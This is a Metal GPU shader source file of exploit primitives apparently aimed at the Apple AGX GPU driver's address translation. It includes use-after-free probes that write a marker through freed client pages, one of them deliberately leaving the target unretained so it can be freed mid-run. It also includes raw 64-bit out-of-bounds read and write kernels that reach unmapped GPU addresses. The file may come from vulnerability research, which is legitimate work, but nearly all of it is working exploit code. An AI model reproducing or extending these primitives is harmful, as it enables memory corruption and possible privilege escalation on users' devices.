#include <metal_stdlib>
using namespace metal;

/*
 * The buffer is the gpu_canary_t header, viewed as eight atomics.
 * 0 started, 1 go, 2 marker, 3 done, 4 timeout.
 *
 * The kernel can only publish `marker` after the observer writes `go`.
 * The observer writes `go` only after the client task is gone, so a
 * post-`go` marker proves the GPU was still translating through a context
 * whose owner had already been torn down.
 */
kernel void canary(device atomic_uint *h [[buffer(0)]],
                   constant uint &limit [[buffer(1)]],
                   uint tid [[thread_position_in_grid]]) {
    if (tid != 0u) return;

    atomic_store_explicit(&h[0], 0x11111111u, memory_order_relaxed);

    uint i = 0u;
    uint g = 0u;
    do {
        g = atomic_load_explicit(&h[1], memory_order_relaxed);
        i++;
    } while (g == 0u && i < limit);

    if (g != 0u) {
        atomic_store_explicit(&h[2], 0xdeadbeefu, memory_order_relaxed);
    } else {
        atomic_store_explicit(&h[4], 1u, memory_order_relaxed);
    }
    atomic_store_explicit(&h[3], 1u, memory_order_relaxed);
}

/*
 * Read-only AGXUAT probe: force the driver to map/own this buffer's GPU VA and
 * write a marker so a CPU read-back shows the GPU actually walked it. Used only
 * to establish residency before reading the L3 PTE; it does not depend on the
 * UAT race.
 */
kernel void agxuat_touch(device uint *p [[buffer(0)]],
                         constant uint &v [[buffer(1)]]) {
    p[0] = v;
}

/*
 * Raw 64-bit GPU VA write/read, transplanted from murk-sus/F1OOB-PoC
 * (metal_cross_object_write: wr64/rd64). The buffer binding is only used as
 * the base pointer; `delta` reaches an address the Metal driver never saw, so
 * the driver does not install or retain a mapping for it. Used to exercise a
 * page-table entry installed by the probe.
 */
kernel void wr64(device ulong *buf [[buffer(0)]],
                 constant long &delta [[buffer(1)]],
                 constant ulong &val [[buffer(2)]]) {
    buf[delta / 8] = val;
}

kernel void rd64(device ulong *buf [[buffer(0)]],
                 constant long &delta [[buffer(1)]],
                 device ulong *out [[buffer(2)]]) {
    out[0] = buf[delta / 8];
}

/*
 * Split gate/target UAF probe.
 *
 * g is the live app-group gate page (0 started, 1 go, 3 done, 4 timeout).
 * t is the target page, owned only by the client. The host never maps it.
 * After go the GPU writes the marker into t through the client's UAT
 * translation; if t's pages were freed and reused by the host's victim pool,
 * the marker shows up in that pool.
 */
kernel void uaf(device atomic_uint *g [[buffer(0)]],
                device atomic_uint *t [[buffer(1)]],
                constant uint &limit [[buffer(2)]],
                uint tid [[thread_position_in_grid]]) {
    if (tid != 0u) return;

    atomic_store_explicit(&g[0], 0x11111111u, memory_order_relaxed);

    uint i = 0u;
    uint v = 0u;
    do {
        v = atomic_load_explicit(&g[1], memory_order_relaxed);
        i++;
    } while (v == 0u && i < limit);

    if (v != 0u) {
        atomic_store_explicit(&t[0], 0xdeadbeefu, memory_order_relaxed);
        atomic_store_explicit(&g[3], 1u, memory_order_relaxed);
    } else {
        atomic_store_explicit(&g[4], 1u, memory_order_relaxed);
    }
}

/*
 * Argument-buffer variant: the gate is bound directly (retained by the
 * command buffer); the target is reached through an argument buffer and is
 * deliberately NOT bound to the encoder, so the command buffer does not
 * retain it. The app can free the target while the kernel spins.
 */
struct UAFArgs {
    device atomic_uint *target;
};

kernel void uaf_ab(device atomic_uint *g [[buffer(0)]],
                   device UAFArgs &args [[buffer(1)]],
                   constant uint &limit [[buffer(2)]],
                   uint tid [[thread_position_in_grid]]) {
    if (tid != 0u) return;

    atomic_store_explicit(&g[0], 0x11111111u, memory_order_relaxed);

    uint i = 0u;
    uint v = 0u;
    do {
        v = atomic_load_explicit(&g[1], memory_order_relaxed);
        i++;
    } while (v == 0u && i < limit);

    if (v != 0u) {
        atomic_store_explicit(args.target, 0xdeadbeefu, memory_order_relaxed);
        atomic_store_explicit(&g[3], 1u, memory_order_relaxed);
    } else {
        atomic_store_explicit(&g[4], 1u, memory_order_relaxed);
    }
}
